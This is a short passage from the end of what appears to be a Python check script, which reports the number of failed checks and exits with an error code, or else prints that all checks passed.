    print(f"{len(failures)} check(s) failed")
    sys.exit(1)
print("All checks passed")
